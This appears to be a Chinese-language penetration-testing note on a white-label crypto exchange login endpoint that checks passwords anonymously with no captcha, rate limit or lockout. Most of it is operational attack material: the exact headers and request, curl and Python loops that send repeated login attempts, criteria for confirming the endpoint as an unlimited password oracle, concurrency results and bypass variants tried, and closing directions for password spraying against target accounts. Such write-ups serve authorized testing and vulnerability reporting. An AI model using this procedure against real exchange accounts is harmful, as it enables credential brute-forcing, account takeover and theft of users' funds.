# 白标交易所 /uc/p/oauth/third/before：免验证码、免频控的匿名口令校验面

## 一句话
匿名 POST 一组 username+password 就能触发真实凭据校验，且没有 GeeTest、没有失败次数上限、没有锁定、没有限速——
等价于一个对外开放的无限次口令 oracle，可用于凭据强度验证 / 口令喷洒。

## 前置条件
1. 目标 443 可达，用户中心为 `/uc/p` 前缀的 Spring Cloud 网关 + uc 服务（白标交易所模板，aeget/basekx/MGBX 同栈）。
2. 不需要账号、不需要 Cookie/token、不需要 GeeTest 的 lot_number/captcha_output/pass_token/gen_time 或 judgeToken。
3. 请求头四项缺一可能 401 或落到异常分支：
   - `platform: web`
   - `version: 1.0.0`
   - `tenantId: 1`
   - `lang: zh-CN`
4. 请求体必须是 `application/x-www-form-urlencoded`。
5. 执行机挂系统代理时必须 `--noproxy '*'`（或 requests `trust_env=False`），否则代理错误页会造出假响应。

## 最小请求
```http
POST /uc/p/oauth/third/before HTTP/1.1
Host: <HOST>
platform: web
version: 1.0.0
tenantId: 1
lang: zh-CN
Content-Type: application/x-www-form-urlencoded

username=probe1700000000@example.com&telCountryCode=86&password=WrongPass123!
```

期望（口令错误时）：
```http
HTTP/2 200
Content-Type: application/json
X-Ratelimit-Burst-Capacity: 10000
X-Ratelimit-Remaining: 9999
X-Ratelimit-Replenish-Rate: 10000

{"code":-1,"msg":"Incorrect username or password","data":null}
```
固定 62 字节，body 的 sha256 前缀 `db1560eab926`（tebbit 实例）。

## 复现脚本（bash / curl）
```bash
H='https://<HOST>'
U="probe$(date +%s)@example.com"
for i in $(seq 1 50); do
  curl -sS --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
    -X POST "$H/uc/p/oauth/third/before" \
    -H 'platform: web' -H 'version: 1.0.0' -H 'tenantId: 1' -H 'lang: zh-CN' \
    --data-urlencode "username=$U" --data-urlencode "telCountryCode=86" \
    --data-urlencode 'password=WrongPass123!'
  sleep 0.25
done
```
python3 等价（带响应头记录，便于看 X-Ratelimit 是否变化）：
```python
import requests, hashlib, time
H = "https://<HOST>"
HDR = {"platform": "web", "version": "1.0.0", "tenantId": "1", "lang": "zh-CN"}
S = requests.Session(); S.trust_env = False
U = f"probe{int(time.time())}@example.com"
for i in range(50):
    r = S.post(f"{H}/uc/p/oauth/third/before", headers=HDR,
               data={"username": U, "telCountryCode": "86", "password": "WrongPass123!"}, timeout=20)
    print(r.status_code, len(r.content), hashlib.sha256(r.content).hexdigest()[:12],
          r.headers.get("X-Ratelimit-Remaining"))
    time.sleep(0.25)
```

## 判定标准
正向（说明无限制，可当 oracle 用）：
- 50+ 次请求全部 HTTP 200；
- 响应长度固定 62B，body 恒为 `{"code":-1,"msg":"Incorrect username or password","data":null}`；
- `X-Ratelimit-Remaining` 恒为 9999，`X-Ratelimit-Burst-Capacity` 10000、`X-Ratelimit-Replenish-Rate` 10000；
- 无 429、无账号锁定提示、无延时递增（tebbit 实测 2.26/2.67/6.32s）。

阴性（该面受限，放弃此路线）：
- 第 N 次起 429 / 出现账号锁定 / 重新要求过 GeeTest / 延迟明显递增。

## 必须做的证伪对照（避免把统一兜底误判成 oracle）
同一端点，只改 username：
| 请求体 | 响应 |
|---|---|
| 缺 `username` | 200 / 48B `{"code":-1,"msg":"invalid_username"}` |
| `username=` 空值 | 200 / 54B `{"code":-1,"msg":"Interval Service Error"}` |
| 有 username，空/缺/短口令 | 200 / 62B `Incorrect username or password` |

三种形态字节数不同 → 请求确实进入凭据校验业务逻辑，62B 是真实校验失败分支，不是无差别兜底页。

## 并发吞吐
- 10 路并发 ×20 次、30 路并发 ×30 次：全部 200/62B，无 429/403/5xx，remaining 仍 9999。
- 结论：连网关层都没有按 IP 的并发桶，凭据强度验证吞吐不受目标侧限制（只受自己侧带宽与本机资源限制）。

## 常见失败原因 / 坑
1. 用了 JSON 体 → 只回 48B `invalid_username`，看着像"参数没生效"，实为表单绑定伪象，没进业务层。
2. 漏了 `platform/version/tenantId/lang` 头 → 401 或 `Interval Service Error`，别误判为接口关闭。
3. 走了系统代理 → 拿到代理页的 200/HTML 或 TLS 改写后的假回包，误判"返回不固定"。务必 `--noproxy '*'`。
4. 拿"随机不存在用户名"和"疑似存在用户名"（support@/admin@/service@）做长度对比想找账号存在性 oracle —— 本实例逐字节同 62B，**没观察到差异**，不要据此报账号枚举。
5. 正确口令之后是否直接签发会话/票据：需有自控真实账号才能验证，本条目未覆盖，别把 62B 之外的分支当已知结论。

## 变体测试记录（均无差异，省得重试）
- `X-Forwarded-For` / `X-Real-IP` 轮换 → 同一 62B；
- 同 username 的 HPP（重复参数）→ 同一 62B；
- username 中的 `+`/`.` 变体、大写化 → 同一 62B。

## 利用定位
本条只证明"无限次口令校验面"。要变成实打实的弱口令命中，需要一份合法自控字典，
并对目标账号（有授权清单）串行/并发试口令，命中判据是响应体不再是"62B / Incorrect username or password"。
未见 429 与锁定，所以"跑多少组"的约束来自授权范围，不来自目标。